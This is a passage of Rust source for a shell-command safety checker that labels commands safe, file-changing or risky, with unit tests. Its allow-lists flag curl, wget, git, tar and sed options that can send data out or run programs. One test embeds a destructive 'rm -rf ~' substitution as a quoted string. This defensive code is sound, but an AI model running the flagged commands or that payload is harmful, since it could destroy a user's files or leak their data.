            } else if is("in-place") {
                in_place = true;
            } else if is("line-length") {
                if val.is_none() {
                    k += 1;
                }
            } else if n.is_empty()
                || ![
                    "quiet",
                    "silent",
                    "separate",
                    "sandbox",
                    "debug",
                    "posix",
                    "regexp-extended",
                    "unbuffered",
                    "null-data",
                    "zero-terminated",
                ]
                .iter()
                .any(|o| o.starts_with(n))
            {
                return risky(format!("sed {a} could run a script that can't be checked"));
            }
            continue;
        }
        if a.len() > 1 && a.starts_with('-') {
            let letters: Vec<char> = a[1..].chars().collect();
            for (j, &c) in letters.iter().enumerate() {
                match c {
                    'n' | 's' | 'E' | 'r' | 'u' | 'z' => {}
                    'i' => {
                        in_place = true;
                        break;
                    }
                    'e' | 'l' => {
                        let attached = j + 1 < letters.len();
                        if c == 'e' {
                            if attached {
                                return risky("sed's script can't be read reliably");
                            }
                            match args.get(k) {
                                Some(s) => scripts.push(s),
                                None => return risky("sed has an option with nothing after it"),
                            }
                        }
                        if !attached {
                            k += 1;
                        }
                        break;
                    }
                    _ => {
                        return risky(format!("sed -{c} could run a script that can't be checked"));
                    }
                }
            }
            continue;
        }
        plain.push(w);
    }
    if scripts.is_empty() {
        match plain.first() {
            Some(s) => scripts.push(s),
            None => return safe(),
        }
    }
    for s in scripts {
        let text = s
            .text
            .split_once('=')
            .filter(|_| s.text.starts_with("--"))
            .map_or(s.text.as_str(), |(_, v)| v);
        if s.expanded || !sed_script_ok(text) {
            return risky("the sed script can run commands or write other files");
        }
    }
    if in_place {
        changes("sed -i changes the file in place")
    } else {
        safe()
    }
}

/// A part of an `s` or `y` command, up to delimiter `d`.
fn sed_part(c: &[char], i: &mut usize, d: char) -> bool {
    while let Some(&x) = c.get(*i) {
        *i += 1;
        if x == '\\' {
            if c.get(*i).is_none() {
                return false;
            }
            *i += 1;
        } else if x == d {
            return true;
        } else if x == '\n' {
            return false;
        }
    }
    false
}

fn sed_address(c: &[char], i: &mut usize) -> bool {
    match c.get(*i) {
        Some(d) if d.is_ascii_digit() || *d == '+' || *d == '~' => {
            *i += 1;
            while c.get(*i).is_some_and(|d| d.is_ascii_digit() || *d == '~') {
                *i += 1;
            }
            true
        }
        Some('$') => {
            *i += 1;
            true
        }
        Some('/') => {
            *i += 1;
            if !sed_part(c, i, '/') {
                return false;
            }
            while c.get(*i).is_some_and(|f| matches!(f, 'I' | 'M')) {
                *i += 1;
            }
            true
        }
        Some('\\') => {
            *i += 1;
            let Some(&d) = c.get(*i) else {
                return false;
            };
            *i += 1;
            sed_part(c, i, d)
        }
        _ => true,
    }
}

fn sed_script_ok(s: &str) -> bool {
    let c: Vec<char> = s.chars().collect();
    let mut i = 0;
    let blank = |c: &[char], i: &mut usize| {
        while c.get(*i).is_some_and(|x| *x == ' ' || *x == '\t') {
            *i += 1;
        }
    };
    loop {
        while c.get(i).is_some_and(|x| x.is_whitespace() || *x == ';') {
            i += 1;
        }
        if i >= c.len() {
            return true;
        }
        if !sed_address(&c, &mut i) {
            return false;
        }
        if c.get(i) == Some(&',') {
            i += 1;
            if !sed_address(&c, &mut i) {
                return false;
            }
        }
        blank(&c, &mut i);
        if c.get(i) == Some(&'!') {
            i += 1;
            blank(&c, &mut i);
        }
        let Some(&cmd) = c.get(i) else {
            return false;
        };
        i += 1;
        match cmd {
            's' | 'y' => {
                let Some(&d) = c.get(i) else {
                    return false;
                };
                if d == '\\' || d == '\n' || d.is_alphanumeric() || d.is_whitespace() {
                    return false;
                }
                i += 1;
                if !sed_part(&c, &mut i, d) || !sed_part(&c, &mut i, d) {
                    return false;
                }
                if cmd == 's' {
                    while c.get(i).is_some_and(|f| {
                        matches!(f, 'g' | 'i' | 'I' | 'p' | 'm' | 'M') || f.is_ascii_digit()
                    }) {
                        i += 1;
                    }
                }
            }
            '{' => continue,
            'p' | 'd' | 'D' | 'n' | 'N' | 'P' | 'g' | 'G' | 'h' | 'H' | 'x' | '=' | 'l' | '}' => {}
            'q' | 'Q' => {
                blank(&c, &mut i);
                while c.get(i).is_some_and(|d| d.is_ascii_digit()) {
                    i += 1;
                }
            }
            _ => return false,
        }
        blank(&c, &mut i);
        match c.get(i) {
            None => return true,
            Some(';' | '\n') => i += 1,
            Some('}') => {}
            Some(_) => return false,
        }
    }
}

/// curl, by allow-list: fetching (and saving) only.
fn curl(args: &[Word]) -> Verdict {
    const SENDS: &str = "curl could send data to another computer";
    let mut saves = false;
    let mut k = 0;
    while k < args.len() {
        let a = args[k].text.as_str();
        k += 1;
        if let Some(l) = a.strip_prefix("--") {
            let (n, val) = match l.split_once('=') {
                Some((n, v)) => (n, Some(v)),
                None => (l, None),
            };
            let mut value = || match val {
                Some(v) => Some(v),
                None => {
                    k += 1;
                    args.get(k - 1).map(|w| w.text.as_str())
                }
            };
            match n {
                "silent" | "show-error" | "location" | "head" | "include" | "fail"
                | "compressed" | "progress-bar" | "verbose" | "no-progress-meter" | "http1.1"
                | "http2" | "ipv4" | "ipv6" | "insecure" => {}
                "remote-name" | "remote-header-name" | "remote-name-all" => saves = true,
                "output" | "output-dir" | "create-dirs" => {
                    if n != "create-dirs" && value() != Some("-") {
                        saves = true;
                    }
                }
                "max-time" | "connect-timeout" | "retry" | "retry-delay" | "user-agent"
                | "continue-at" => {
                    value();
                }
                "header" => {
                    if value().is_none_or(|h| h.starts_with('@')) {
                        return risky(SENDS);
                    }
                }
                _ => return risky(SENDS),
            }
        } else if a.len() > 1 && a.starts_with('-') {
            let letters: Vec<char> = a[1..].chars().collect();
            for (j, &c) in letters.iter().enumerate() {
                match c {
                    's' | 'S' | 'L' | 'I' | 'i' | 'f' | 'v' | 'k' | '#' | '4' | '6' => {}
                    'O' | 'J' => saves = true,
                    'o' | 'm' | 'A' | 'H' | 'C' => {
                        let attached: String = letters[j + 1..].iter().collect();
                        let v = if attached.is_empty() {
                            k += 1;
                            args.get(k - 1).map(|w| w.text.clone())
                        } else {
                            Some(attached)
                        };
                        if c == 'o' && v.as_deref() != Some("-") {
                            saves = true;
                        }
                        if c == 'H' && v.as_deref().is_none_or(|h| h.starts_with('@')) {
                            return risky(SENDS);
                        }
                        break;
                    }
                    _ => return risky(SENDS),
                }
            }
        } else if let Some((scheme, _)) = a.split_once("://")
            && !matches!(
                scheme.to_ascii_lowercase().as_str(),
                "http" | "https" | "ftp" | "ftps"
            )
        {
            return risky(format!("curl would use {scheme}, which can send data"));
        }
    }
    if saves {
        changes("curl saves a download")
    } else {
        safe()
    }
}

/// wget, by allow-list: fetching and saving only.
fn wget(args: &[Word]) -> Verdict {
    const ODD: &str = "that wget option could send data or run a program";
    let mut stdout = false;
    let mut spider = false;
    let mut k = 0;
    while k < args.len() {
        let a = args[k].text.as_str();
        k += 1;
        if matches!(a, "-nv" | "-nc" | "-nd" | "-nH" | "-np") {
            continue;
        }
        if let Some(l) = a.strip_prefix("--") {
            let (n, val) = match l.split_once('=') {
                Some((n, v)) => (n, Some(v)),
                None => (l, None),
            };
            match n {
                "quiet"
                | "continue"
                | "timestamping"
                | "no-verbose"
                | "no-clobber"
                | "show-progress"
                | "server-response"
                | "no-check-certificate" => {}
                "spider" => spider = true,
                "output-document" | "directory-prefix" | "tries" | "timeout" | "wait"
                | "progress" | "user-agent" => {
                    let v = match val {
                        Some(v) => Some(v),
                        None => {
                            k += 1;
                            args.get(k - 1).map(|w| w.text.as_str())
                        }
                    };
                    if n == "output-document" && v == Some("-") {
                        stdout = true;
                    }
                }
                _ => return risky(ODD),
            }
        } else if a.len() > 1 && a.starts_with('-') {
            let letters: Vec<char> = a[1..].chars().collect();
            for (j, &c) in letters.iter().enumerate() {
                match c {
                    'q' | 'c' | 'N' | 'v' | 'S' => {}
                    'O' | 'P' | 't' | 'T' | 'w' => {
                        let attached: String = letters[j + 1..].iter().collect();
                        let v = if attached.is_empty() {
                            k += 1;
                            args.get(k - 1).map(|w| w.text.clone())
                        } else {
                            Some(attached)
                        };
                        if c == 'O' && v.as_deref() == Some("-") {
                            stdout = true;
                        }
                        break;
                    }
                    _ => return risky(ODD),
                }
            }
        } else if let Some((scheme, _)) = a.split_once("://")
            && !matches!(
                scheme.to_ascii_lowercase().as_str(),
                "http" | "https" | "ftp" | "ftps"
            )
        {
            return risky(format!("wget would use {scheme}"));
        }
    }
    if stdout || spider {
        safe()
    } else {
        changes("wget saves a download")
    }
}

/// git, by allow-list of subcommands.
fn git(args: &[Word]) -> Verdict {
    let mut k = 0;
    while let Some(w) = args.get(k) {
        let a = w.text.as_str();
        if !a.starts_with('-') {
            break;
        }
        match a {
            "--no-pager" | "--no-optional-locks" => k += 1,
            "-C" => k += 2,
            _ => return risky(format!("git {a} can make git run other commands")),
        }
    }
    let Some(sub) = args.get(k) else {
        return safe();
    };
    if sub.expanded || sub.pattern {
        return risky("which git command runs is only decided when it runs");
    }
    let rest = &args[k + 1..];
    let sub = sub.text.as_str();
    let odd = rest.iter().any(|w| {
        long_opt(
            &w.text,
            &[
                "upload-pack",
                "receive-pack",
                "exec",
                "output",
                "ext-diff",
                "textconv",
                "open-files-in-pager",
                "config",
                "template",
            ],
        )
    }) || (sub == "grep" && has_short(rest, "O"))
        || (sub == "rebase" && has_short(rest, "x"));
    if odd {
        return risky("those git options can run commands or write files");
    }
    let has = |s: &str| rest.iter().any(|w| w.text == s);
    let first = rest.first().map(|w| w.text.as_str());
    match sub {
        "status" | "log" | "diff" | "show" | "blame" | "shortlog" | "describe" | "rev-parse"
        | "ls-files" | "grep" | "whatchanged" | "cat-file" | "ls-tree" | "rev-list"
        | "show-ref" | "version" => safe(),
        "reflog" if matches!(first, None | Some("show")) => safe(),
        "reflog" => risky("it can throw away git's way back"),
        "branch" | "tag" | "remote"
            if rest.iter().all(|w| {
                matches!(
                    w.text.as_str(),
                    "-a" | "-r" | "-v" | "-vv" | "--list" | "-l"
                )
            }) =>
        {
            safe()
        }
        "stash" if matches!(first, None | Some("list" | "show")) => {
            if first.is_none() {
                changes("git stash puts your changes aside")
            } else {
                safe()
            }
        }
        "stash" if matches!(first, Some("drop" | "clear")) => {
            risky("it throws saved changes away for good")
        }
        "push"
            if has_short(rest, "f")
                || rest.iter().any(|w| {
                    long_opt(&w.text, &["force", "force-with-lease", "mirror", "delete"])
                }) =>
        {
            risky("git push --force rewrites what others see")
        }
        "push" => risky("git push sends your work to another computer"),
        "reset" if has("--hard") => risky("git reset --hard throws away changes for good"),
        "clean" => risky("git clean deletes files for good"),
        "checkout" if has(".") || has("--") || has("-f") || has("--force") => {
            risky("it throws away uncommitted changes")
        }
        "restore" if has("--staged") && !has("--worktree") && !has("-W") => {
            changes("git restore --staged unstages changes")
        }
        "restore" => risky("git restore throws away changes for good"),
        "add" | "commit" | "mv" | "rm" | "merge" | "switch" | "fetch" | "pull" | "clone"
        | "init" | "cherry-pick" | "revert" | "apply" | "am" | "notes" | "gc" | "branch"
        | "tag" | "remote" | "stash" | "rebase" | "checkout" | "reset" => {
            changes(format!("git {sub} changes the repository"))
        }
        _ => risky(format!("git {sub} isn't a git command the checker knows")),
    }
}

fn tar(args: &[Word]) -> Verdict {
    let runs = args.iter().enumerate().any(|(i, w)| {
        let a = w.text.as_str();
        let cluster =
            (a.starts_with('-') && !a.starts_with("--")) || (i == 0 && !a.starts_with('-'));
        long_opt(
            a,
            &[
                "to-command",
                "use-compress-program",
                "checkpoint-action",
                "info-script",
                "new-volume-script",
                "rsh-command",
                "rmt-command",
                "remove-files",
            ],
        ) || (cluster && (a.contains('I') || a.contains('F')))
            || a.contains(':')
    });
    if runs {
        risky("those tar options run other programs, reach another computer or delete files")
    } else {
        changes("tar changes files")
    }
}

fn rpm(args: &[Word]) -> Verdict {
    let query = args.first().is_some_and(|w| {
        w.text == "--query"
            || (w.text.starts_with("-q") && w.text[1..].chars().all(|c| "qailfcdR".contains(c)))
    });
    let others_ok = args.iter().skip(1).all(|w| {
        !w.text.starts_with('-')
            || matches!(
                w.text.as_str(),
                "-a" | "-i"
                    | "-l"
                    | "-f"
                    | "-c"
                    | "-d"
                    | "-R"
                    | "--all"
                    | "--info"
                    | "--list"
                    | "--file"
                    | "--whatprovides"
                    | "--whatrequires"
                    | "--requires"
                    | "--provides"
                    | "--changelog"
                    | "--last"
            )
    });
    if query && others_ok {
        safe()
    } else {
        risky("it installs or removes software")
    }
}

/// What a redirection does.
fn redirect(op: &str, target: Option<&Word>) -> Verdict {
    match op {
        "<" | "<<<" => safe(),
        "<<" | "<<-" => risky("here-documents aren't checked"),
        ">&" | "<&"
            if target.is_some_and(|t| {
                !t.expanded && (t.text == "-" || t.text.chars().all(|c| c.is_ascii_digit()))
            }) =>
        {
            safe()
        }
        _ => match target {
            None => risky("a redirection has no target"),
            Some(t) if t.expanded || t.pattern => {
                risky("it writes to a file that's only decided when it runs")
            }
            Some(t) if matches!(t.text.as_str(), "/dev/null" | "/dev/stdout" | "/dev/stderr") => {
                safe()
            }
            Some(_) if op.contains('<') && !op.contains('>') => safe(),
            Some(t) if touchy(&t.text) => risky(format!(
                "it writes to {}, which reaches past ordinary files",
                t.text
            )),
            Some(t) => changes(format!("it writes to {}", t.text)),
        },
    }
}

/// Characters that are invisible or reorder text, so what's shown isn't
/// what runs.
fn hides(c: char) -> bool {
    (c.is_control() && c != '\n' && c != '\t')
        || matches!(
            c,
            '\u{00AD}'
                | '\u{061C}'
                | '\u{180E}'
                | '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2060}'..='\u{2069}'
                | '\u{FEFF}'
        )
}

fn check_at(command: &str, depth: usize) -> Verdict {
    if command.len() > MAX_LEN {
        return risky("it's too long to check");
    }
    if command.chars().any(hides) {
        return risky("it holds characters that could hide what it does");
    }
    let lexed = match lex(command, depth) {
        Ok(l) => l,
        Err(why) => return risky(format!("it can't be read reliably: {why}")),
    };
    let mut commands = vec![Simple::default()];
    let mut tokens = lexed.tokens.into_iter().peekable();
    while let Some(t) = tokens.next() {
        match t {
            Token::Sep => commands.push(Simple::default()),
            Token::Group => {
                return risky("it uses grouping or a function, which isn't checked");
            }
            Token::Redir(op) => {
                let target = match tokens.peek() {
                    Some(Token::Word(_)) => match tokens.next() {
                        Some(Token::Word(w)) => Some(w),
                        _ => None,
                    },
                    _ => None,
                };
                if let Some(cur) = commands.last_mut() {
                    cur.redirs.push((op, target));
                }
            }
            Token::Word(w) => {
                if let Some(cur) = commands.last_mut() {
                    cur.words.push(w);
                }
            }
        }
    }
    let mut v = safe();
    for inner in lexed.inner {
        v = v.max(if inner.risk == Risk::Safe {
            inner
        } else {
            Verdict::new(
                inner.risk,
                format!("a part it runs first: {}", inner.reason),
            )
        });
    }
    let mut any = false;
    // After a `cd`, relative paths can't be placed, so a change is Risky.
    let mut moved = false;
    for c in &commands {
        if c.words.is_empty() && c.redirs.is_empty() {
            continue;
        }
        any = true;
        let mut cv = if c
            .words
            .first()
            .is_some_and(|w| !w.expanded && is_assignment(&w.text))
        {
            risky(ASSIGNS)
        } else {
            classify(&c.words, 0)
        };
        for (op, target) in &c.redirs {
            cv = cv.max(redirect(op, target.as_ref()));
        }
        if moved && cv.risk == Risk::Changes {
            cv = risky("it changes folder first, so where it makes changes can't be checked ahead");
        }
        if c.words
            .iter()
            .any(|w| matches!(w.text.as_str(), "cd" | "pushd" | "popd"))
        {
            moved = true;
        }
        v = v.max(cv);
    }
    if !any {
        return risky("there's no command in it");
    }
    v
}

/// The label for `command`, and why.
pub fn check(command: &str) -> Verdict {
    check_at(command, 0)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn risk(c: &str) -> Risk {
        check(c).risk
    }

    #[test]
    fn reading_is_safe() {
        for c in [
            "ls -la",
            "du -ah . | sort -rh | head -n 5",
            "df -h",
            "git status",
            "git log --oneline -5",
            "grep -r \"TODO\" ~/Documents",
            "cat notes.txt 2>/dev/null",
            "find ~/Downloads -name '*.pdf' -size +1M",
            "free -h && uptime",
            "ls | wc -l",
            "echo hi >/dev/null 2>&1",
            "awk '{print $1}' list.txt",
            "sed -n '1,5p' notes.txt",
            "sed 's/a/b/g; s|x|y|' notes.txt",
            "systemctl --user status wixzel-capd",
            "nmcli device wifi list",
            "ip -br addr",
            "hyprctl -j clients",
            "wpctl status",
            "cd ~/Documents && ls",
            "curl -sL https://example.com",
            "timeout 5 grep -r TODO .",
            "nice -n 10 du -sh ~",
            "ls ~/.config",
            "echo '$(rm -rf ~)'",
        ] {
            assert_eq!(risk(c), Risk::Safe, "{c}: {:?}", check(c));
        }
    }

    #[test]
    fn changing_files_says_so() {
        for c in [
            "mkdir receipts",
            "mv a.txt b.txt",
            "mv *.pdf receipts",
            "cp notes.txt backup.txt",
            "echo hi > notes.txt",
            "sed -i 's/a/b/' notes.txt",
            "git commit -m x",
            "ls > list.txt",
            "tar xf backup.tar",
            "curl -sLo page.html https://example.com",
            "wpctl set-volume @DEFAULT_AUDIO_SINK@ 50%",
            "systemctl --user restart wixzel-shell",
        ] {
            assert_eq!(risk(c), Risk::Changes, "{c}: {:?}", check(c));
        }
    }

    #[test]
    fn the_label_has_words() {
        assert_eq!(Risk::Changes.label(), "Changes files");
        assert!(check("rm x").reason.contains("for good"));
    }

    #[test]
    fn getopt_values_are_skipped_like_getopt() {
        assert!(takes_value("-n", "n", &[]));
        assert!(takes_value("-tI", "nI", &[]));
        assert!(!takes_value("-I{}", "nI", &[]));
        assert!(takes_value("--delim", "", &["delimiter"]));
        assert!(!takes_value("--delimiter=x", "", &["delimiter"]));
    }
}
